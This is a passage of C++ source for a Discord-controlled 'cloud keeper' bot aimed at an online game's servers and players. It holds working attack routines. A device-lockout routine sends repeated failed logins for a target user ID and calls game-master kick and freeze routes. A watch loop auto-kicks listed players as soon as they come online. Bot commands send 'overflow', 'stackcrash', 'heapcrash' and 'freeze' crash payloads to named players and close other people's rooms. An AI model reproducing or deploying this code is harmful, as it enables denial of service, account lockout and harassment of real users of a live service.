        auto rdec = xxteaDecrypt(raw);
        size_t roff = 0;
        json rmsg = mpRead(rdec.data(), rdec.size(), roff);
        if (rmsg.is_array() && rmsg.size() >= 3 && rmsg[2].is_string()) {
            std::string mn = rmsg[2].get<std::string>();
            if (mn == "rename_success") { outCode = 0; closeSock(sock); return true; }
            if (mn == "rename_fail") {
                if (rmsg.size() >= 6 && rmsg[5].is_array() && !rmsg[5].empty() && rmsg[5][0].is_number_integer()) {
                    outCode = rmsg[5][0].get<int64_t>();
                }
                closeSock(sock);
                return false;
            }
        }
    }
    closeSock(sock);
    return false;
}

struct DeviceLimitResult {
    bool ok = false;
    std::string devId;
    int64_t hitCode = 0;
};

DeviceLimitResult runDeviceLimitSequence(int64_t targetUin, const std::string& knownDevId = "", int rounds = 20, int64_t selfUin = 0) {
    if (targetUin <= 1000 || isOwnedUin(std::to_string(targetUin))) return {};
    std::string devId = trim(knownDevId);
    if (devId.empty() || devId == "cantget") {
        devId = "WIN" + md5Hex("devlimit:" + std::to_string(targetUin));
    }
    int64_t myUin = (selfUin > 1000) ? selfUin : CONFIG::DEFAULT_MAIN_UIN;
    int64_t hitCode = 0;
    bool anyHttp = false;
    int nRounds = std::max(1, std::min(rounds, 30));

    for (int i = 1; i <= nRounds; ++i) {
        std::string badHex = randomHex(8);
        std::string sessId = md5Hex(devId + std::to_string((int64_t)nowSec()) + badHex);
        bool isReg = (i % 3 == 0);
        std::string ep = isReg ? "auth/reg" : "auth/login";
        json attach = {
            {"env", CONFIG::ENV},
            {"channel", CONFIG::CHANNEL},
            {"app_version", CONFIG::APP_VER},
            {"device_id", devId},
            {"lang", CONFIG::LANG},
            {"client_type", CONFIG::CLIENT_TYPE},
            {"session_id", sessId}
        };
        json body = isReg
            ? json{{"mode", "fast"}, {"data", {{"passwd", "err_" + badHex}}}, {"attach", attach}}
            : json{{"mode", "uin"}, {"data", {{"uin", targetUin}, {"passwd", "err_" + badHex}}}, {"attach", attach}};
        json reg = acchmPost(ep, body, devId, sessId);
        if (reg.is_object()) {
            anyHttp = true;
            int64_t rc = jint(reg, "code", -1);
            if (rc == 1040 || rc == 4105 || rc == 1041 || rc == 4114) {
                hitCode = rc;
            }
        }
        sleepMs(80);
    }

    bool okCp = false;
    okCp = cpRoutemore("gm.kick", targetUin, {json{{"FreezeEndTime", 999999999}}}, myUin) || okCp;
    okCp = cpRoutemore("data.capture", targetUin, {54188}, myUin) || okCp;
    return {anyHttp || hitCode > 0 || okCp, devId, hitCode};
}

struct WatchEntry {
    int64_t uin = 0;
    std::string chId;
    std::string nick;
    std::string devId;
    bool autoKick = true;
    double autoKickUntil = 0.0;
    bool autoKickTips = false;
    std::string autoKickTipsText;
    int autoKickTipsCount = 3;
    double lastKickTs = 0.0;
};
std::mutex gWatchMtx;
std::map<int64_t, WatchEntry> gWatchMap;
std::atomic<bool> gWatchStandby{true};

bool isFriendOnlineOrInRoom(const json& fi, std::string* outRid = nullptr) {
    if (!fi.is_object() || fi.empty()) return false;
    bool online = fi.contains("online")
               && ((fi["online"].is_boolean() && fi["online"].get<bool>())
                   || (fi["online"].is_number_integer() && fi["online"].get<int64_t>() != 0));
    json rs = parseLuaStatusinfo(fi.contains("statusinfo") ? fi["statusinfo"] : json());
    std::string rid = jstr(rs, "room_id");
    if (rid.empty() && fi.contains("roomstatus") && fi["roomstatus"].is_object()) {
        rid = jstr(fi["roomstatus"], "roomid");
    }
    if (outRid) *outRid = rid;
    return online || !rid.empty();
}

void loadWatchEntries() {
    json data = json::object();
    std::string envJson = trim(envStr("MW_WATCH_JSON"));
    if (!envJson.empty()) {
        try { data = json::parse(envJson); } catch (...) {}
    }
    if (!data.is_object() || data.empty()) {
        std::string wf = envStr("MW_WATCH_FILE", "mw_watch_cloud.json");
        std::ifstream ifs(wf);
        if (!ifs.is_open()) ifs.open("../mw_watch.json");
        if (ifs.is_open()) {
            try { ifs >> data; } catch (...) {}
        }
    }
    if (!data.is_object()) return;

    std::lock_guard<std::mutex> lk(gWatchMtx);
    gWatchMap.clear();
    double now = nowSec();
    for (auto it = data.begin(); it != data.end(); ++it) {
        if (!it.value().is_object()) continue;
        const json& v = it.value();
        if (!v.value("auto_kick", false)) continue;
        int64_t uin = jint(v, "uin", isAllDigits(it.key()) ? std::stoll(it.key()) : 0LL);
        if (uin <= 1000 || isOwnedUin(std::to_string(uin))) continue;
        double untilTs = v.contains("auto_kick_until") && v["auto_kick_until"].is_number()
            ? v["auto_kick_until"].get<double>() : 0.0;
        if (untilTs > 0.0 && now >= untilTs) continue;

        WatchEntry e;
        e.uin = uin;
        e.chId = jstr(v, "channel_id");
        e.nick = jstr(v, "last_nick");
        e.devId = trim(jstr(v, "dev"));
        e.autoKick = true;
        e.autoKickUntil = untilTs;
        e.autoKickTips = v.value("auto_kick_tips", false);
        e.autoKickTipsText = trim(jstr(v, "auto_kick_tips_text"));
        e.autoKickTipsCount = std::max(0, std::min((int)jint(v, "auto_kick_tips_count", 3), 10));
        gWatchMap[uin] = std::move(e);
    }
    std::printf("%s [watch] Loaded %zu active Auto-Kick target(s) (active only when main UIN %s is offline)\n",
                timeStr().c_str(), gWatchMap.size(), gMainUinStr.c_str());
    std::fflush(stdout);
}

void runWatchLoop(const std::string& token, std::atomic<bool>& stopFlag) {
    bool announcedState = false;
    while (!stopFlag.load()) {
        sleepMs(6000);
        if (stopFlag.load()) break;

        int64_t mainUin = CONFIG::DEFAULT_MAIN_UIN;
        {
            std::lock_guard<std::mutex> lk(gAuthMtx);
            if (isAllDigits(gMainUinStr)) mainUin = std::stoll(gMainUinStr);
        }

        // Only fire GitHub Auto-Kick when main UIN is offline / not hanging the game.
        json mainFi = cpQueryFriendInfo(mainUin);
        if (!mainFi.is_object() || mainFi.empty()) {
            if (gWatchStandby.load()) continue;
        } else {
            bool mainOnline = isFriendOnlineOrInRoom(mainFi);
            bool prevStandby = gWatchStandby.exchange(mainOnline);
            if (!announcedState || mainOnline != prevStandby) {
                announcedState = true;
                size_t cnt = 0;
                { std::lock_guard<std::mutex> lk(gWatchMtx); cnt = gWatchMap.size(); }
                std::printf("%s [watch] Main UIN %lld is %s -> GitHub Auto-Kick %s (%zu target(s))\n",
                            timeStr().c_str(), (long long)mainUin,
                            mainOnline ? "ONLINE" : "OFFLINE",
                            mainOnline ? "STANDBY (PC active)" : "ACTIVE",
                            cnt);
                std::fflush(stdout);
            }
            if (mainOnline) continue;
        }

        double now = nowSec();
        std::vector<WatchEntry> activeList;
        {
            std::lock_guard<std::mutex> lk(gWatchMtx);
            for (auto& [u, w] : gWatchMap) {
                if (!w.autoKick) continue;
                if (w.autoKickUntil > 0.0 && now >= w.autoKickUntil) {
                    w.autoKick = false;
                    continue;
                }
                activeList.push_back(w);
            }
        }
        if (activeList.empty()) continue;

        std::map<int64_t, json> batchMap;
        for (size_t off = 0; off < activeList.size() && !stopFlag.load(); off += 40) {
            std::vector<int64_t> chunk;
            for (size_t i = off; i < std::min(activeList.size(), off + 40); ++i) {
                chunk.push_back(activeList[i].uin);
            }
            json b = cpBatchFriendInfo(chunk);
            if (b.is_object()) {
                for (auto bit = b.begin(); bit != b.end(); ++bit) {
                    if (isAllDigits(bit.key()) && bit.value().is_object()) {
                        batchMap[std::stoll(bit.key())] = bit.value();
                    }
                }
            }
        }

        for (const auto& w : activeList) {
            if (stopFlag.load()) break;
            auto it = batchMap.find(w.uin);
            if (it == batchMap.end()) continue;
            std::string rid;
            if (!isFriendOnlineOrInRoom(it->second, &rid)) continue;
            if (now - w.lastKickTs < 12.0) continue;

            {
                std::lock_guard<std::mutex> lk(gWatchMtx);
                if (gWatchMap.count(w.uin)) gWatchMap[w.uin].lastKickTs = now;
            }
            if (w.autoKickTips && !w.autoKickTipsText.empty()) {
                cpSendDirect(w.uin, "tips", w.autoKickTipsText);
                if (w.autoKickTipsCount > 0) sleepMs(w.autoKickTipsCount * 1000);
            }
            bool kOk = kickCrashUin(w.uin, mainUin);
            auto [cOk, _m2] = cpSendDirect(w.uin, "capture", "", 25);
            DeviceLimitResult dl = runDeviceLimitSequence(w.uin, w.devId, 20, mainUin);
            bool ovOk = false;
            if (!rid.empty()) {
                auto [o, _m3] = cpSendDirect(w.uin, "overflow", "DATA_OVERFLOW", 60, 1024, "all");
                ovOk = o;
            }
            std::printf("%s [watch] Auto-Kick %lld (PC offline) kick=%d cap=%d devlimit=%d(code=%lld) ov=%d\n",
                        timeStr().c_str(), (long long)w.uin, kOk ? 1 : 0, cOk ? 1 : 0,
                        dl.ok ? 1 : 0, (long long)dl.hitCode, ovOk ? 1 : 0);
            std::fflush(stdout);
            if (!w.chId.empty() && !token.empty()) {
                std::string label = w.nick.empty() ? ("`" + std::to_string(w.uin) + "`")
                                                   : ("**" + w.nick + "** (`" + std::to_string(w.uin) + "`)");
                std::string dlTxt = dl.hitCode > 0 ? (" + BanDev `" + std::to_string(dl.hitCode) + "`")
                                  : (dl.ok ? " + BanDev" : "");
                discordReply(token, w.chId, "", "[Watch GitHub | PC Offline] Phat hien " + label
                             + " online" + (rid.empty() ? "" : (" trong phong `" + rid + "`"))
                             + " -> da ban combo Auto-Kick" + dlTxt + " (`" + ((kOk || cOk || dl.ok || ovOk) ? "OK" : "ERR") + "`).");
            }
        }
    }
}

void handleDiscordCommand(const std::string& token, const json& msg) {
    if (msg.contains("author") && msg["author"].is_object()
        && msg["author"].contains("bot") && msg["author"]["bot"].is_boolean()
        && msg["author"]["bot"].get<bool>()) return;
    std::string content = jstr(msg, "content");
    if (content.empty()) return;
    char pfx = content[0];
    if (pfx != '?' && pfx != '!' && pfx != '.') return;
    std::string body = trim(content.substr(1));
    auto parts = splitWords(body);
    if (parts.empty()) return;
    std::string cmd = toLowerAscii(parts[0]);
    std::string chId = jstr(msg, "channel_id");
    std::string msgId = jstr(msg, "id");
    if (chId.empty()) return;
    auto argAt = [&](size_t idx, const std::string& def = "") -> std::string {
        return (idx < parts.size()) ? parts[idx] : def;
    };

    if (cmd == "help" || cmd == "lenh" || cmd == "commands" || cmd == "h") {
        json embed = {
            {"title", "[Cloud GitHub] Danh Sach Lenh 24/7 (Khong Can PC)"},
            {"description", "Tien to `?`, `!` hoac `.` | Preset: `all_4`, `both_main`, `hat_main`, `chat_main`, `chat_old`, `hat_vnew`"},
            {"color", 0x2ECC71},
            {"fields", json::array({
                {{"name", "Cloud 24/7"}, {"value",
                    "`?dongkhac [preset]` (`?dckhac`, `?kickcloud`) - Dong/kick phong nguoi khac, giu phong minh\n"
                    "`?dongcloud [preset|all]` (`?tatcloud`, `?dc`) - Tat treo & dong phong (`all` = dong sach)\n"
                    "`?treocloud [so] [preset]` (`?tc`, `?mc`) - Bat/doi so phong treo\n"
                    "`?keocloud <UID> [map] [ten]` (`?kc`, `?epcloud`) - Keo UID vao Cloud\n"
                    "`?cloudstatus` (`?ghstatus`) - Xem trang thai treo"}, {"inline", false}},
                {{"name", "Tac Dong Game & Theo Doi"}, {"value",
                    "`?checkuid <UID>` (`?uid`, `?check`) | `?kick <UID>` | `?capture <UID> [so]`\n"
                    "`?bandev <UID>` (`?ban1040`, `?ban4105`, `?devlimit`) | `?tips <UID> <text>`\n"
                    "`?resetnick <UID> [text]` | `?routemore <UID>`\n"
                    "`?overflow <UID> [so]` (`?flood`, `?stackcrash`, `?heapcrash`, `?freeze`)\n"
                    "`?watch <UID>` (`?td`) | `?unwatch <UID>` (`?untd`) | `?watchlist` (`?dstd`)\n"
                    "`?doitenbot [ten]` (`?renamepool`)"}, {"inline", false}}
            })}
        };
        json payload = {{"embeds", json::array({embed})}};
        if (!msgId.empty()) payload["message_reference"] = {{"message_id", msgId}, {"fail_if_not_exists", false}};
        discordRest(token, "POST", "/channels/" + chId + "/messages", payload);
        return;
    }

    std::string rest = (body.size() > parts[0].size()) ? trim(body.substr(parts[0].size())) : "";
    auto tailAfter = [&](const std::string& firstArg) -> std::string {
        if (firstArg.empty()) return rest;
        size_t p = rest.find(firstArg);
        return (p == std::string::npos) ? "" : trim(rest.substr(p + firstArg.size()));
    };

    if (cmd == "checkuid" || cmd == "uid" || cmd == "check" || cmd == "hd" || cmd == "hoso" || cmd == "panel" || cmd == "menu" || cmd == "p") {
        std::string uStr = argAt(1);
        if (uStr.empty() && (cmd == "panel" || cmd == "menu" || cmd == "p")) uStr = std::to_string(CONFIG::DEFAULT_MAIN_UIN);
        if (!isAllDigits(uStr)) { discordReply(token, chId, msgId, "Dung: `?checkuid <UID>` hoac `?panel [UID]`"); return; }
        discordRest(token, "POST", "/channels/" + chId + "/typing", json::object());
        json emb = buildFullProfileEmbed(std::stoll(uStr));
        json payload = {{"embeds", json::array({emb})}};
        if (!msgId.empty()) payload["message_reference"] = {{"message_id", msgId}, {"fail_if_not_exists", false}};
        discordRest(token, "POST", "/channels/" + chId + "/messages", payload);
        return;
    }

    if (cmd == "bandev" || cmd == "ban1040" || cmd == "ban4105" || cmd == "devlimit") {
        std::string uStr = argAt(1);
        if (!isAllDigits(uStr)) { discordReply(token, chId, msgId, "Dung: `?bandev <UID>`"); return; }
        int64_t uin = std::stoll(uStr);
        std::string knownDev;
        {
            std::lock_guard<std::mutex> lk(gWatchMtx);
            auto it = gWatchMap.find(uin);
            if (it != gWatchMap.end()) knownDev = it->second.devId;
        }
        discordRest(token, "POST", "/channels/" + chId + "/typing", json::object());
        DeviceLimitResult dl = runDeviceLimitSequence(uin, knownDev, 20);
        std::string codeTxt = dl.hitCode > 0 ? (" (`code=" + std::to_string(dl.hitCode) + "`)") : "";
        discordReply(token, chId, msgId, std::string(dl.ok ? "[Cloud GitHub] Da ban `device_limit (1040/4105)`" : "[Cloud GitHub] Loi gui `device_limit`")
                     + " toi UID `" + uStr + "`" + codeTxt + " | Dev: `" + dl.devId + "`.");
        return;
    }

    if (cmd == "kick" || cmd == "capture" || cmd == "tips" || cmd == "resetnick"
        || cmd == "routemore" || cmd == "allroute" || cmd == "combo"
        || cmd == "overflow" || cmd == "flood" || cmd == "stackcrash" || cmd == "sc"
        || cmd == "heapcrash" || cmd == "hc" || cmd == "freeze") {
        std::string uStr = argAt(1);
        if (!isAllDigits(uStr)) { discordReply(token, chId, msgId, "Dung: `?" + cmd + " <UID> ...`"); return; }
        int64_t uin = std::stoll(uStr);
        discordRest(token, "POST", "/channels/" + chId + "/typing", json::object());
        std::string mode = cmd;
        std::string txt = tailAfter(uStr);
        int cnt = 1, plen = 1024;
        std::string vec = "all";
        if (cmd == "capture") {
            cnt = isAllDigits(argAt(2)) ? std::stoi(argAt(2)) : 5;
        } else if (cmd == "routemore" || cmd == "allroute" || cmd == "combo") {
            mode = "routemore_all";
        } else if (cmd == "overflow" || cmd == "flood" || cmd == "stackcrash" || cmd == "sc" || cmd == "heapcrash" || cmd == "hc" || cmd == "freeze") {
            mode = "overflow";
            cnt = isAllDigits(argAt(2)) ? std::stoi(argAt(2)) : 120;
            plen = isAllDigits(argAt(3)) ? std::stoi(argAt(3)) : 1024;
            if (cmd == "stackcrash" || cmd == "sc") vec = "stack";
            else if (cmd == "heapcrash" || cmd == "hc") vec = "heap";
            else if (cmd == "freeze") vec = "freeze";
            else if (!argAt(4).empty()) vec = argAt(4);
        }
        auto [ok, desc] = cpSendDirect(uin, mode, txt, cnt, plen, vec);
        discordReply(token, chId, msgId, std::string(ok ? "[Cloud GitHub] Da gui `" : "[Cloud GitHub] Loi gui `") + desc + "` toi UID `" + uStr + "`.");
        return;
    }

    if (cmd == "keocloud" || cmd == "kc" || cmd == "epcloud" || cmd == "ec" || cmd == "moicloud") {
        std::string uStr = argAt(1);
        if (!isAllDigits(uStr)) { discordReply(token, chId, msgId, "Dung: `?keocloud <UID> [hat|chat|MapID|RoomID] [Ten phong]`"); return; }
        std::string spec = argAt(2, "hat");
        std::string title = tailAfter(spec);
        discordRest(token, "POST", "/channels/" + chId + "/typing", json::object());
        json r = cloudInviteUid(std::stoll(uStr), spec, title, envStr("MW_PASSWORD", ""));
        if (r.value("ok", false)) {
            discordReply(token, chId, msgId, "[Cloud GitHub] Da keo UID `" + uStr + "` vao phong Cloud `" + jstr(r, "room_id") + "`.");
        } else {
            discordReply(token, chId, msgId, "[Cloud GitHub] Loi keocloud: `" + jstr(r, "error", "failed") + "`.");
        }
        return;
    }

    if (cmd == "watch" || cmd == "theodoi" || cmd == "td" || cmd == "autokick" || cmd == "ak") {
        std::string uStr = argAt(1);
        if (!isAllDigits(uStr)) { discordReply(token, chId, msgId, "Dung: `?watch <UID>`"); return; }
        int64_t uin = std::stoll(uStr);
        {
            std::lock_guard<std::mutex> lk(gWatchMtx);
            auto& e = gWatchMap[uin];
            e.uin = uin;
            e.chId = chId;
            e.autoKick = true;
            e.autoKickUntil = 0.0;
        }
        discordReply(token, chId, msgId, "[Watch GitHub] Dang theo doi & tu kick UID `" + uStr + "` (tu chay khi PC offline).");
        return;
    }

    if (cmd == "unwatch" || cmd == "huytheodoi" || cmd == "untd") {
        std::string uStr = argAt(1);
        if (!isAllDigits(uStr)) { discordReply(token, chId, msgId, "Dung: `?unwatch <UID>`"); return; }
        {
            std::lock_guard<std::mutex> lk(gWatchMtx);
            gWatchMap.erase(std::stoll(uStr));
        }
        discordReply(token, chId, msgId, "[Watch GitHub] Da huy theo doi UID `" + uStr + "`.");
        return;
    }

    if (cmd == "watchlist" || cmd == "dstd" || cmd == "dangtheodoi" || cmd == "watches") {
        std::string s;
        size_t cnt = 0;
        {
            std::lock_guard<std::mutex> lk(gWatchMtx);
            for (const auto& [u, w] : gWatchMap) {
                if (!w.autoKick) continue;
                ++cnt;
                if (cnt <= 40) s += (s.empty() ? "`" : ", `") + std::to_string(u) + "`";
            }
        }
        std::string modeTxt = gWatchStandby.load() ? "STANDBY (PC dang online)" : "ACTIVE (PC offline)";
        std::string extra = (cnt > 40) ? (" ... (+" + std::to_string(cnt - 40) + " UID)") : "";
        discordReply(token, chId, msgId, cnt == 0
            ? ("[Watch GitHub | " + modeTxt + "] Danh sach trong.")
            : ("[Watch GitHub | " + modeTxt + "] Dang theo doi `" + std::to_string(cnt) + "` UID: " + s + extra));
        return;
    }

    if (cmd == "doitenbot" || cmd == "renamepool" || cmd == "renamebot") {
        std::string baseName = rest.empty() ? "MiniBot" : rest;
        discordRest(token, "POST", "/channels/" + chId + "/typing", json::object());
        std::vector<PoolAccount> poolCopy;
        { std::lock_guard<std::mutex> lk(gAuthMtx); poolCopy = gPool; }
        int okCnt = 0;
        std::string lines;
        for (size_t i = 0; i < poolCopy.size(); ++i) {
            const auto& acc = poolCopy[i];
            std::string sessId = md5Hex(acc.devId + std::to_string((int64_t)nowSec()));
            json body = {
                {"mode", "uin"},
                {"data", {{"uin", acc.uin}, {"passwd", acc.passwd}}},
                {"attach", {{"env", CONFIG::ENV}, {"channel", CONFIG::CHANNEL}, {"app_version", CONFIG::APP_VER},
                            {"device_id", acc.devId}, {"lang", CONFIG::LANG}, {"client_type", CONFIG::CLIENT_TYPE}, {"session_id", sessId}}}
            };
            json reg = acchmPost("auth/login", body, acc.devId, sessId);
            if (!reg.is_object() || jint(reg, "code", -1) != 0) {
                lines += "\n- `" + std::to_string(acc.uin) + "`: login_failed";
                continue;
            }
            std::string tok = jstr(reg["data"]["authinfo"], "token");
            std::string tryName = (i == 0) ? baseName : (baseName + std::to_string(i));
            if (tryName.size() > 20) tryName = tryName.substr(0, 20);
            int64_t code = -1;
            bool ok = acchmRenameWs(acc.uin, tok, acc.devId, tryName, code);
            if (ok) ++okCnt;
            lines += "\n- `" + std::to_string(acc.uin) + "` -> **" + (ok ? tryName : ("ERR(" + std::to_string(code) + ")")) + "**";
            sleepMs(200);
        }
        discordReply(token, chId, msgId, "**[Cloud GitHub] Doi ten Pool Bot (`" + std::to_string(okCnt) + "/" + std::to_string(poolCopy.size()) + "`):**" + lines);
        return;
    }

    if (cmd == "dongkhac" || cmd == "dongcloudkhac" || cmd == "dckhac" || cmd == "kickcloud" || cmd == "clearcloud") {
        std::string pkey;
        { std::lock_guard<std::mutex> lk(gHoldMtx); pkey = !argAt(1).empty() ? argAt(1) : gHoldPreset; }
        auto mlist = resolvePresetMaps(pkey);
        std::set<std::string> ownIds;
        { std::lock_guard<std::mutex> lk(gHoldMtx); ownIds = gRuntimeSpawnedIds; }
        discordRest(token, "POST", "/channels/" + chId + "/typing", json::object());
        CloseBatchResult res = closeCloudRoomsDetailed(mlist, CloseMode::OTHER_ONLY, false, ownIds);
        if (res.items.empty()) {
            discordReply(token, chId, msgId, "Khong co phong Cloud nao cua nguoi khac tren `" + pkey + "` (giu nguyen phong minh).");
            return;
        }
        int hit = 0;
        std::string lines;
        for (size_t i = 0; i < res.items.size(); ++i) {
            const auto& it = res.items[i];
            if (it.closedApi || it.kicked > 0) ++hit;
            if (i < 15) {
                lines += "\n- `" + it.rid + "` (" + it.mname + ", chu `" + it.owner + "`): kick `" + std::to_string(it.kicked) + "` nguoi";
            }
        }
        if (res.items.size() > 15) lines += "\n... (+" + std::to_string(res.items.size() - 15) + " phong khac)";
        discordReply(token, chId, msgId, "**[Cloud GitHub] Dong Phong Nguoi Khac (`" + std::to_string(hit) + "/" + std::to_string(res.items.size()) + "` phong, kick `" + std::to_string(res.kickedCnt) + "` UIN, giu nguyen phong minh):**" + lines);
        return;
    }

    if (cmd == "dongcloud" || cmd == "tatcloud" || cmd == "dc" || cmd == "closecloud") {
        std::string a1 = toLowerAscii(argAt(1));
        bool incAll = (a1 == "all" || a1 == "tatca" || a1 == "full" || a1 == "*");
        std::string pkey;
        { std::lock_guard<std::mutex> lk(gHoldMtx); pkey = (!a1.empty() && !incAll) ? argAt(1) : gHoldPreset; }
        gHoldEnabled.store(false);
        auto mlist = resolvePresetMaps(pkey);
        std::set<std::string> ownIds;
        { std::lock_guard<std::mutex> lk(gHoldMtx); ownIds = gRuntimeSpawnedIds; }
        discordRest(token, "POST", "/channels/" + chId + "/typing", json::object());
        CloseBatchResult res = closeCloudRoomsDetailed(mlist, incAll ? CloseMode::ALL_ROOMS : CloseMode::OWNED_ONLY, false, ownIds);
        discordReply(token, chId, msgId, "**[Cloud GitHub] Da TAT treo & dong `" + std::to_string(res.closedCnt) + "` phong, kick `" + std::to_string(res.kickedCnt) + "` UIN (`" + pkey + "`).**");
        return;
    }

    if (cmd == "treocloud" || cmd == "tc" || cmd == "holdcloud" || cmd == "mocloud" || cmd == "mc") {
        int qty = isAllDigits(argAt(1)) ? std::stoi(argAt(1)) : gHoldTarget.load();
        std::string pkey = argAt(2);
        {
            std::lock_guard<std::mutex> lk(gHoldMtx);
            if (!pkey.empty()) gHoldPreset = pkey;
            pkey = gHoldPreset;
        }
        gHoldTarget.store(std::max(1, qty));
        gHoldEnabled.store(true);
        discordReply(token, chId, msgId, "**[Cloud GitHub] Da BAT treo `" + std::to_string(gHoldTarget.load()) + "` phong/map tren `" + pkey + "`.**");
        return;
    }

    if (cmd == "cloudstatus" || cmd == "ghstatus" || cmd == "trangthaicloud") {
        std::string snap;
        {
            std::lock_guard<std::mutex> lk(gStatusMtx);
            snap = gLatestStatus.dump(2);
        }
        discordReply(token, chId, msgId, "```json\n" + snap.substr(0, 1850) + "\n```");
        return;
    }
}

void runDiscordBotLoop(const std::string& token, std::atomic<bool>& stopFlag) {
    if (token.empty()) return;
    std::printf("%s [discord] Starting headless Discord Gateway listener...\n", timeStr().c_str());
    std::fflush(stdout);
    std::string sessionId;
    std::atomic<int64_t> lastSeq{-1};
    while (!stopFlag.load()) {
        DiscordWsConn ws;
        if (!ws.connect("gateway.discord.gg", "/?v=10&encoding=json")) {
            sleepMs(4000);
            continue;
        }
        std::atomic<bool> alive{true};
        std::atomic<int> hbMs{41250};
#ifdef _WIN32
        std::thread hbThread;
#else
        double nextHbTs = 0.0;
#endif
        std::string raw;
        while (!stopFlag.load() && alive.load()) {
#ifndef _WIN32
            if (nextHbTs > 0.0 && nowSec() >= nextHbTs) {
                nextHbTs = nowSec() + (hbMs.load() / 1000.0);
                int64_t seq = lastSeq.load();
                json seqV = (seq >= 0) ? json(seq) : json(nullptr);
                if (!ws.sendText(json{{"op", 1}, {"d", seqV}}.dump())) break;
            }
            if (!ws.pollReadable(250)) continue;
#endif
            if (!ws.recvText(raw)) break;
            json pkt;
            try { pkt = json::parse(raw); } catch (...) { continue; }
            if (!pkt.is_object()) continue;
            if (pkt.contains("s") && pkt["s"].is_number_integer()) lastSeq.store(pkt["s"].get<int64_t>());
            int op = (int)jint(pkt, "op", -1);
            const json& d = pkt.contains("d") ? pkt["d"] : json();
            if (op == 10 && d.is_object()) {
                hbMs.store(std::max(5000, (int)jint(d, "heartbeat_interval", 41250)));
#ifndef _WIN32
                nextHbTs = nowSec() + (hbMs.load() / 1000.0);
#else
                if (!hbThread.joinable()) {
                    hbThread = std::thread([&ws, &alive, &stopFlag, &hbMs, &lastSeq]() {
                        int waited = 0;
                        while (!stopFlag.load() && alive.load()) {
                            sleepMs(250);
                            waited += 250;
                            if (waited >= hbMs.load()) {
                                waited = 0;
                                int64_t seq = lastSeq.load();
                                json seqV = (seq >= 0) ? json(seq) : json(nullptr);
                                if (!ws.sendText(json{{"op", 1}, {"d", seqV}}.dump())) break;
                            }
                        }
                    });
                }
#endif
                int64_t seq = lastSeq.load();
                if (!sessionId.empty() && seq >= 0) {
                    ws.sendText(json{{"op", 6}, {"d", {{"token", token}, {"session_id", sessionId}, {"seq", seq}}}}.dump());
                } else {
                    ws.sendText(json{{"op", 2}, {"d", {
                        {"token", token},
                        {"intents", 37377},
                        {"properties", {{"os", "linux"}, {"browser", "cloud_keeper"}, {"device", "cloud_keeper"}}}
                    }}}.dump());
                }
            } else if (op == 1) {
                int64_t seq = lastSeq.load();
                json seqV = (seq >= 0) ? json(seq) : json(nullptr);
                ws.sendText(json{{"op", 1}, {"d", seqV}}.dump());
            } else if (op == 7 || op == 9) {
                if (op == 9) { sessionId.clear(); lastSeq.store(-1); }
                break;
            } else if (op == 0) {
                std::string t = jstr(pkt, "t");
                if (t == "READY" && d.is_object()) {
                    sessionId = jstr(d, "session_id");
                    std::printf("%s [discord] Gateway READY (headless commands active: ?dongkhac, ?dongcloud, ?treocloud, ?cloudstatus)\n", timeStr().c_str());
                    std::fflush(stdout);
                } else if (t == "MESSAGE_CREATE" && d.is_object()) {
                    std::thread([token, d]() {
                        try { handleDiscordCommand(token, d); } catch (...) {}
                    }).detach();
                }
            }
        }
        alive.store(false);
        ws.close();
#ifdef _WIN32
        if (hbThread.joinable()) hbThread.join();
#endif
        if (!stopFlag.load()) sleepMs(3000);
    }
}

} // namespace
} // namespace keeper_cloud

int main(int argc, char* argv[]) {
    using namespace keeper_cloud;
#ifdef _WIN32
    WSADATA wsa{};
    WSAStartup(MAKEWORD(2, 2), &wsa);
#else
    curl_global_init(CURL_GLOBAL_DEFAULT);
#endif

    bool runOnce = (envStr("MW_KEEPER_ONCE") == "1");
    bool dryRun = (envStr("MW_KEEPER_DRY") == "1");
    std::string action = toLowerAscii(trim(envStr("MW_ACTION", "keep")));
    CloseMode closeMode = CloseMode::OWNED_ONLY;
    bool runCloseOnly = false;
    if (action == "close_owned" || action == "close" || envStr("MW_CLOSE_OWNED") == "1") {
        runCloseOnly = true;
        closeMode = CloseMode::OWNED_ONLY;
    } else if (action == "close_other" || action == "close_others" || action == "other") {
        runCloseOnly = true;
        closeMode = CloseMode::OTHER_ONLY;
    } else if (action == "close_all" || action == "all") {
        runCloseOnly = true;
        closeMode = CloseMode::ALL_ROOMS;
    }
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--once") runOnce = true;
        else if (a == "--dry") dryRun = true;
        else if (a == "--close-owned") { runCloseOnly = true; closeMode = CloseMode::OWNED_ONLY; }
        else if (a == "--close-other") { runCloseOnly = true; closeMode = CloseMode::OTHER_ONLY; }
        else if (a == "--close-all") { runCloseOnly = true; closeMode = CloseMode::ALL_ROOMS; }
    }

    int targetPerMap = std::max(1, envInt("MW_TARGET_PER_MAP", 10));
    int maxPlayer = std::max(1, std::min(envInt("MW_MAX_PLAYER", 6), 40));
    std::string presetKey = envStr("MW_PRESET_KEY", "all_4");
    std::string password = envStr("MW_PASSWORD", "");
    std::string discordToken = trim(envStr("DISCORD_TOKEN"));
    int runSeconds = envInt("MW_RUN_SECONDS", 0);
    int httpPort = envInt("PORT", envInt("MW_HTTP_PORT", 0));

    loadPoolAccounts();
    loadWatchEntries();
    auto mapList = resolvePresetMaps(presetKey);

    if (runCloseOnly) {
        closeCloudRoomsDetailed(mapList, closeMode, dryRun);
        cpCloseUnlocked();
#ifndef _WIN32
        curl_global_cleanup();
#endif
        return 0;
    }

    gHoldTarget.store(targetPerMap);
    { std::lock_guard<std::mutex> lk(gHoldMtx); gHoldPreset = presetKey; }

    std::atomic<bool> stopFlag{false};
    std::thread httpThread;
    if (httpPort > 0 && !runOnce) {
        httpThread = std::thread([httpPort, &stopFlag]() { runHealthServer(httpPort, stopFlag); });
    }
    std::thread discordThread;
    std::thread watchThread;
    if (!runOnce) {
        watchThread = std::thread([discordToken, &stopFlag]() { runWatchLoop(discordToken, stopFlag); });
        if (!discordToken.empty()) {
            discordThread = std::thread([discordToken, &stopFlag]() { runDiscordBotLoop(discordToken, stopFlag); });
        }
    }

    double startTs = nowSec();
    double lastHeartbeat = 0.0;
    int64_t totalSpawned = 0;
    std::map<std::string, std::pair<std::string, double>> pending;

    std::printf("%s [keeper] Started standalone Cloud Keeper (target=%d/map, preset=%s, once=%d, dry=%d, maxRun=%ds)\n",
                timeStr().c_str(), targetPerMap, presetKey.c_str(), runOnce ? 1 : 0, dryRun ? 1 : 0, runSeconds);
    std::fflush(stdout);

    while (true) {
        double now = nowSec();
        double tickStart = now;
